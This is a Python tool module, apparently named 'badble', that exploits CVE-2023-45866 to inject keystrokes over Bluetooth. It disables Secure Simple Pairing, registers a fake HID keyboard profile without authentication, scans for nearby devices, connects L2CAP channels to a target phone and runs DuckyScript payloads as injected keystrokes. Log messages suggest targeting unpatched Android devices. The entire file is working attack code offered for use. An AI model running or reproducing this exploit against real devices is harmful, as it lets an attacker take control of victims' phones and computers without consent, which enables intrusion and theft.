#!/usr/bin/env python3
import os
import struct
import subprocess
import threading
import time
import logging
log = logging.getLogger('badble')
DBUS_AVAILABLE = False
try:
    import dbus
    import dbus.mainloop.glib
    dbus.mainloop.glib.DBusGMainLoop(set_as_default=True)
    DBUS_AVAILABLE = True
except ImportError:
    pass
BLUETOOTH_AVAILABLE = False
try:
    import bluetooth as _bt
    BLUETOOTH_AVAILABLE = True
except ImportError:
    _bt = None
_MOD_NONE = 0
_MOD_LCTRL = 1
_MOD_LSHIFT = 2
_MOD_LALT = 4
_MOD_LGUI = 8
_KEY_ENTER = 40
_KEY_ESCAPE = 41
_KEY_BACKSPACE = 42
_KEY_TAB = 43
_KEY_SPACE = 44
_KEY_DELETE = 76
_KEY_RIGHT = 79
_KEY_LEFT = 80
_KEY_DOWN = 81
_KEY_UP = 82
_ASCII_MAP: dict = {}

def _init_ascii_map():
    for i, ch in enumerate('abcdefghijklmnopqrstuvwxyz'):
        _ASCII_MAP[ch] = (4 + i, False)
        _ASCII_MAP[ch.upper()] = (4 + i, True)
    digit_keys = [30, 31, 32, 33, 34, 35, 36, 37, 38, 39]
    for i, ch in enumerate('1234567890'):
        _ASCII_MAP[ch] = (digit_keys[i], False)
    for ch, kc in {' ': 44, '-': 45, '=': 46, '[': 47, ']': 48, '\\': 49, ';': 51, "'": 52, '`': 53, ',': 54, '.': 55, '/': 56}.items():
        _ASCII_MAP[ch] = (kc, False)
    for ch, kc in {'!': 30, '@': 31, '#': 32, '$': 33, '%': 34, '^': 35, '&': 36, '*': 37, '(': 38, ')': 39, '_': 45, '+': 46, '{': 47, '}': 48, '|': 49, ':': 51, '"': 52, '~': 53, '<': 54, '>': 55, '?': 56}.items():
        _ASCII_MAP[ch] = (kc, True)
_init_ascii_map()
_NAMED_KEYS = {'ENTER': _KEY_ENTER, 'RETURN': _KEY_ENTER, 'ESCAPE': _KEY_ESCAPE, 'ESC': _KEY_ESCAPE, 'BACKSPACE': _KEY_BACKSPACE, 'DELETE': _KEY_DELETE, 'TAB': _KEY_TAB, 'SPACE': _KEY_SPACE, 'UP': _KEY_UP, 'DOWN': _KEY_DOWN, 'LEFT': _KEY_LEFT, 'RIGHT': _KEY_RIGHT, 'F1': 58, 'F2': 59, 'F3': 60, 'F4': 61, 'F5': 62, 'F6': 63, 'F7': 64, 'F8': 65, 'F9': 66, 'F10': 67, 'F11': 68, 'F12': 69}
_MOD_NAMES = {'CTRL': _MOD_LCTRL, 'CONTROL': _MOD_LCTRL, 'SHIFT': _MOD_LSHIFT, 'ALT': _MOD_LALT, 'GUI': _MOD_LGUI, 'WINDOWS': _MOD_LGUI, 'SUPER': _MOD_LGUI, 'META': _MOD_LGUI}
_SDP_RECORD_XML = '<?xml version="1.0" encoding="UTF-8" ?>\n<record>\n  <attribute id="0x0001"><sequence><uuid value="0x1124"/></sequence></attribute>\n  <attribute id="0x0004"><sequence><sequence><uuid value="0x0100"/><uint16 value="0x0011"/></sequence><sequence><uuid value="0x0011"/></sequence></sequence></attribute>\n  <attribute id="0x0005"><sequence><uuid value="0x1002"/></sequence></attribute>\n  <attribute id="0x0009"><sequence><sequence><uuid value="0x1124"/><uint16 value="0x0100"/></sequence></sequence></attribute>\n  <attribute id="0x0100"><text value="Keyboard"/></attribute>\n  <attribute id="0x0101"><text value="Bluetooth HID Keyboard"/></attribute>\n  <attribute id="0x0200"><uint16 value="0x0100"/></attribute>\n  <attribute id="0x0201"><uint16 value="0x0111"/></attribute>\n  <attribute id="0x0202"><uint8 value="0x40"/></attribute>\n  <attribute id="0x0203"><uint8 value="0x00"/></attribute>\n  <attribute id="0x0204"><boolean value="true"/></attribute>\n  <attribute id="0x0205"><boolean value="true"/></attribute>\n  <attribute id="0x0206"><sequence><sequence><uint8 value="0x22"/><text encoding="hex" value="05010906a101850175019508050719e029e715002501810295017508810395057501050819012905910295017503910195067508150026ff000507190029ff8100c0"/></sequence></sequence></attribute>\n  <attribute id="0x020b"><uint16 value="0x0100"/></attribute>\n  <attribute id="0x020c"><uint16 value="0x0c80"/></attribute>\n  <attribute id="0x020d"><boolean value="true"/></attribute>\n  <attribute id="0x020e"><boolean value="true"/></attribute>\n</record>'
_state = {'method': 'dbus' if DBUS_AVAILABLE else 'sdptool', 'dbus_available': DBUS_AVAILABLE, 'bt_available': BLUETOOTH_AVAILABLE, 'scanning': False, 'connecting': False, 'connected': False, 'target_addr': '', 'target_name': '', 'adapter': 'hci0', 'running_payload': False, 'keys_sent': 0, 'scan_results': [], 'log': [], 'last_error': ''}
_intr_sock = None
_ctrl_sock = None
_scan_thread = None
_conn_thread = None
_ducky_thread = None

def _log(msg: str):
    t = time.strftime('%H:%M:%S')
    entry = f'[{t}] {msg}'
    _state['log'].append(entry)
    if len(_state['log']) > 200:
        _state['log'].pop(0)
    _state['last_error'] = msg
    log.info(msg)

def _setup_adapter_dbus(adapter: str='hci0') -> bool:
    try:
        bus = dbus.SystemBus()
        obj = bus.get_object('org.bluez', f'/org/bluez/{adapter}')
        props = dbus.Interface(obj, 'org.freedesktop.DBus.Properties')
        props.Set('org.bluez.Adapter1', 'Powered', dbus.Boolean(True))
        props.Set('org.bluez.Adapter1', 'Alias', dbus.String('BLE Keyboard'))
        props.Set('org.bluez.Adapter1', 'Discoverable', dbus.Boolean(True))
        props.Set('org.bluez.Adapter1', 'Pairable', dbus.Boolean(True))
        _log(f'[D-Bus] Adapter {adapter} configured via BlueZ D-Bus')
        return True
    except Exception as e:
        _log(f'[D-Bus] Adapter setup failed: {e}')
        return False

def _setup_adapter_fallback(adapter: str='hci0') -> bool:
    try:
        subprocess.run(['hciconfig', adapter, 'up'], capture_output=True, timeout=5)
        subprocess.run(['hciconfig', adapter, 'class', '0x002540'], capture_output=True, timeout=5)
        subprocess.run(['hciconfig', adapter, 'piscan'], capture_output=True, timeout=5)
        subprocess.run(['bluetoothctl', 'discoverable', 'on'], capture_output=True, timeout=5)
        subprocess.run(['bluetoothctl', 'pairable', 'on'], capture_output=True, timeout=5)
        _log(f'[Fallback] Adapter {adapter} configured via hciconfig/bluetoothctl')
        return True
    except Exception as e:
        _log(f'[Fallback] Adapter setup failed: {e}')
        return False

def _setup_adapter(adapter: str='hci0') -> bool:
    try:
        idx = adapter.replace('hci', '')
        subprocess.run(['btmgmt', '--index', idx, 'ssp', 'off'], capture_output=True, timeout=5)
        subprocess.run(['btmgmt', '--index', idx, 'connectable', 'on'], capture_output=True, timeout=5)
        subprocess.run(['btmgmt', '--index', idx, 'bondable', 'on'], capture_output=True, timeout=5)
        subprocess.run(['btmgmt', '--index', idx, 'io-cap', '4'], capture_output=True, timeout=5)
        _log(f'[CVE-2023-45866] SSP disabled, io-cap=NoInputNoOutput(4) on {adapter}')
    except Exception as e:
        _log(f'[btmgmt] Warning: {e}')
    if DBUS_AVAILABLE:
        return _setup_adapter_dbus(adapter)
    return _setup_adapter_fallback(adapter)

def _register_hid_dbus() -> bool:
    try:
        bus = dbus.SystemBus()
        mgr = dbus.Interface(bus.get_object('org.bluez', '/org/bluez'), 'org.bluez.ProfileManager1')
        opts = {'Role': dbus.String('server'), 'RequireAuthentication': dbus.Boolean(False), 'RequireAuthorization': dbus.Boolean(False), 'AutoConnect': dbus.Boolean(True), 'ServiceRecord': dbus.String(_SDP_RECORD_XML)}
        mgr.RegisterProfile(dbus.ObjectPath('/org/bluez/hid'), '00001124-0000-1000-8000-00805f9b34fb', opts)
        _log('[D-Bus] HID Keyboard profile registered via ProfileManager1')
        return True
    except Exception as e:
        _log(f'[D-Bus] HID register note: {e}')
        return True

def _register_hid_fallback() -> bool:
    try:
        subprocess.run(['sdptool', 'del', '0x00010001'], capture_output=True, timeout=5)
        r = subprocess.run(['sdptool', 'add', '--handle=0x00010001', 'HID'], capture_output=True, text=True, timeout=8)
        if r.returncode == 0:
            _log('[Fallback] HID profile registered via sdptool')
        else:
            _log(f'[Fallback] sdptool warning: {r.stderr.strip()}')
        return True
    except FileNotFoundError:
        _log('[Fallback] sdptool not found — install bluez-tools')
        return False
    except Exception as e:
        _log(f'[Fallback] sdptool error: {e}')
        return False

def _register_hid() -> bool:
    if DBUS_AVAILABLE:
        ok = _register_hid_dbus()
        if ok:
            _state['method'] = 'dbus'
            return True
    _state['method'] = 'sdptool'
    return _register_hid_fallback()

def start_scan(duration: int=10) -> dict:
    global _scan_thread
    if _state['scanning']:
        return {'status': 'already_scanning'}

    def _worker():
        _state['scanning'] = True
        _state['scan_results'] = []
        _log(f'[Scan] Scanning Classic BT devices ({duration}s)...')
        try:
            if BLUETOOTH_AVAILABLE:
                devices = _bt.discover_devices(duration=duration, lookup_names=True, flush_cache=True, lookup_class=False)
                _state['scan_results'] = [{'addr': a, 'name': n or f'Unknown ({a[:8]})'} for a, n in devices]
                _log(f'[Scan] Found {len(devices)} device(s)')
            else:
                r = subprocess.run(['hcitool', 'scan', '--flush'], capture_output=True, text=True, timeout=duration + 5)
                results = []
                for line in r.stdout.splitlines():
                    parts = line.strip().split('\t')
                    if len(parts) == 2 and ':' in parts[0]:
                        results.append({'addr': parts[0].strip(), 'name': parts[1].strip()})
                _state['scan_results'] = results
                _log(f'[Scan] hcitool found {len(results)} device(s)')
        except Exception as e:
            _log(f'[Scan] Error: {e}')
        finally:
            _state['scanning'] = False
    _scan_thread = threading.Thread(target=_worker, daemon=True)
    _scan_thread.start()
    return {'status': 'started', 'duration': duration}

def start_connect(addr: str, adapter: str='hci0') -> dict:
    global _conn_thread, _ctrl_sock, _intr_sock
    if _state['connecting'] or _state['connected']:
        return {'status': 'already_connecting'}
    _state['target_addr'] = addr
    _state['adapter'] = adapter
    _state['connected'] = False
    _state['keys_sent'] = 0

    def _worker():
        global _ctrl_sock, _intr_sock
        _state['connecting'] = True
        _log(f'[Connect] Setting up adapter {adapter}...')
        if not _setup_adapter(adapter):
            _state['connecting'] = False
            _state['last_error'] = 'Adapter setup failed'
            return
        _register_hid()
        time.sleep(1.5)
        if not BLUETOOTH_AVAILABLE:
            _log('[Connect] ❌ PyBluez not available — cannot open L2CAP sockets')
            _state['last_error'] = 'PyBluez not installed'
            _state['connecting'] = False
            return
        _log(f'[Connect] Establishing ACL link to {addr}...')
        try:
            subprocess.run(['hcitool', '-i', adapter, 'cc', '--role=m', addr], capture_output=True, timeout=8)
            time.sleep(0.8)
            _log(f'[Connect] ACL pre-link sent to {addr}')
        except Exception as e:
            _log(f'[Connect] ACL pre-link warning (non-fatal): {e}')
        _log(f'[Connect] Opening L2CAP Control PSM 0x11 → {addr}...')
        c_sock = None
        try:
            c_sock = _bt.BluetoothSocket(_bt.L2CAP)
            c_sock.settimeout(10)
            c_sock.connect((addr, 17))
            _log('[Connect] ✅ PSM 0x11 (Control) open')
        except Exception as e:
            _log(f'[Connect] ⚠️  PSM 0x11 note: {e} (non-fatal, continuing)')
            if c_sock:
                try:
                    c_sock.close()
                except:
                    pass
            c_sock = None
        _log(f'[Connect] Opening L2CAP Interrupt PSM 0x13 → {addr}...')
        i_sock = None
        try:
            i_sock = _bt.BluetoothSocket(_bt.L2CAP)
            i_sock.settimeout(10)
            i_sock.connect((addr, 19))
            _log('[Connect] ✅ PSM 0x13 (Interrupt) open — probing...')
            null_report = bytes([161, 1, 0, 0, 0, 0, 0, 0, 0, 0])
            i_sock.settimeout(3)
            i_sock.send(null_report)
            i_sock.settimeout(10)
            _log('[Connect] ✅ Probe HID report sent — channel is LIVE!')
            _ctrl_sock = c_sock
            _intr_sock = i_sock
            _state['connected'] = True
            _log(f'[Connect] ✅✅ L2CAP HID FULLY CONNECTED to {addr}')
        except OSError as e:
            errno_code = e.errno if hasattr(e, 'errno') else 0
            if errno_code == 107:
                _log(f'[Connect] ❌ PSM 0x13 ENOTCONN (107) — socket created but L2CAP rejected by phone')
                _log('[Connect] 💡 Phone may need to see this adapter first. Make sure:')
                _log('[Connect]    1. Phone BT is ON and in discoverable mode')
                _log("[Connect]    2. Phone hasn't patched CVE-2023-45866 (try unpatched Android)")
                _log('[Connect]    3. Wait 5s for phone to detect our HID profile, then retry')
            elif errno_code == 111:
                _log(f'[Connect] ❌ PSM 0x13 ECONNREFUSED (111) — phone rejected the L2CAP connection')
                _log('[Connect] 💡 Phone may already be patched against CVE-2023-45866')
            elif errno_code == 110:
                _log(f'[Connect] ❌ PSM 0x13 Timeout — phone not responding on HID interrupt channel')
            else:
                _log(f'[Connect] ❌ PSM 0x13 error [{errno_code}]: {e}')
            _state['last_error'] = f'L2CAP PSM 0x13 failed [{errno_code}]: {e}'
            if i_sock:
                try:
                    i_sock.close()
                except:
                    pass
            if c_sock:
                try:
                    c_sock.close()
                except:
                    pass
            _ctrl_sock = None
            _intr_sock = None
        except Exception as e:
            _log(f'[Connect] ❌ Unexpected error: {e}')
            _state['last_error'] = str(e)
            for s in [i_sock, c_sock]:
                if s:
                    try:
                        s.close()
                    except:
                        pass
            _ctrl_sock = None
            _intr_sock = None
        finally:
            _state['connecting'] = False
    _conn_thread = threading.Thread(target=_worker, daemon=True)
    _conn_thread.start()
    return {'status': 'connecting', 'addr': addr, 'adapter': adapter, 'method': _state['method']}

def disconnect() -> dict:
    global _ctrl_sock, _intr_sock
    _state['connected'] = False
    for sock in [_intr_sock, _ctrl_sock]:
        if sock:
            try:
                sock.close()
            except Exception:
                pass
    _ctrl_sock = None
    _intr_sock = None
    _log('[Connect] Disconnected')
    return {'status': 'disconnected'}

def _send_key(modifier: int, keycode: int):
    if not _intr_sock:
        _log('[Ducky] ❌ intr_sock is None — L2CAP not connected! Call connect() first.')
        raise ConnectionError('No L2CAP interrupt socket — not connected to target')
    report = bytes([161, 1, modifier, 0, keycode, 0, 0, 0, 0, 0])
    release = bytes([161, 1, 0, 0, 0, 0, 0, 0, 0, 0])
    try:
        _intr_sock.send(report)
        time.sleep(0.004)
        _intr_sock.send(release)
        time.sleep(0.02)
    except Exception as e:
        _log(f'[Ducky] ❌ Send failed: {e}')
        _state['connected'] = False
        raise

def _send_string(text: str) -> int:
    count = 0
    for ch in text:
        if ch == '\n':
            _send_key(_MOD_NONE, _KEY_ENTER)
            count += 1
        elif ch == '\t':
            _send_key(_MOD_NONE, _KEY_TAB)
            count += 1
        elif ch in _ASCII_MAP:
            kc, shift = _ASCII_MAP[ch]
            _send_key(_MOD_LSHIFT if shift else _MOD_NONE, kc)
            count += 1
    return count

def parse_duckyscript(script: str) -> list:
    commands = []
    for raw in script.splitlines():
        line = raw.strip()
        if not line or line.startswith('REM ') or line.startswith('//'):
            continue
        parts = line.split(None, 1)
        commands.append((parts[0].upper(), parts[1] if len(parts) > 1 else ''))
    return commands

def _execute_commands(commands: list, stop_check=None) -> int:
    total = 0
    for cmd, arg in commands:
        if stop_check and stop_check():
            break
        if cmd == 'STRING':
            n = _send_string(arg)
            total += n
            _log(f"[Ducky] STRING: {arg[:40]}{('...' if len(arg) > 40 else '')}")
        elif cmd == 'DELAY':
            try:
                ms = int(arg)
            except ValueError:
                ms = 100
            time.sleep(ms / 1000.0)
        elif cmd in ('ENTER', 'RETURN'):
            _send_key(_MOD_NONE, _KEY_ENTER)
            total += 1
        elif cmd == 'TAB':
            _send_key(_MOD_NONE, _KEY_TAB)
            total += 1
        elif cmd in ('ESCAPE', 'ESC'):
            _send_key(_MOD_NONE, _KEY_ESCAPE)
            total += 1
        elif cmd in ('BACKSPACE', 'DELETE', 'SPACE'):
            _send_key(_MOD_NONE, _NAMED_KEYS.get(cmd, 0))
            total += 1
        elif cmd in ('UP', 'DOWN', 'LEFT', 'RIGHT'):
            _send_key(_MOD_NONE, _NAMED_KEYS[cmd])
            total += 1
        elif cmd in _NAMED_KEYS:
            _send_key(_MOD_NONE, _NAMED_KEYS[cmd])
            total += 1
        elif cmd in _MOD_NAMES:
            mod_bit = _MOD_NAMES[cmd]
            if arg:
                au = arg.strip().upper()
                if au in _NAMED_KEYS:
                    _send_key(mod_bit, _NAMED_KEYS[au])
                elif len(arg.strip()) == 1 and arg.strip().lower() in _ASCII_MAP:
                    kc, shift = _ASCII_MAP[arg.strip().lower()]
                    _send_key(mod_bit | (_MOD_LSHIFT if shift else 0), kc)
            total += 1
    return total

def run_duckyscript(script: str, name: str='payload') -> dict:
    global _ducky_thread
    if not _state['connected'] or not _intr_sock:
        return {'status': 'error', 'msg': 'Not connected to target'}
    if _state['running_payload']:
        return {'status': 'error', 'msg': 'Payload already running'}
    _state['running_payload'] = True
    _log(f'[Ducky] Executing: {name}')

    def _worker():
        try:
            commands = parse_duckyscript(script)
            _log(f'[Ducky] Parsed {len(commands)} commands. Starting injection...')
            count = _execute_commands(commands, stop_check=lambda: not _state['running_payload'])
            _state['keys_sent'] += count
            _log(f"[Ducky] ✅ Done! {count} keystrokes injected → {_state['target_addr']}")
        except ConnectionError as e:
            _log(f'[Ducky] ❌ Connection error: {e}')
            _state['connected'] = False
        except Exception as e:
            _log(f'[Ducky] ❌ Error: {e}')
        finally:
            _state['running_payload'] = False
    _ducky_thread = threading.Thread(target=_worker, daemon=True)
    _ducky_thread.start()
    return {'status': 'started', 'name': name}

def stop_payload() -> dict:
    _state['running_payload'] = False
    _log('[Ducky] Payload stopped by user')
    return {'status': 'stopped'}

def get_state() -> dict:
    return {**_state, 'log_tail': _state['log'][-40:]}

def get_scan_results() -> list:
    return _state['scan_results']

def is_connected() -> bool:
    return _state['connected']

def is_scanning() -> bool:
    return _state['scanning']
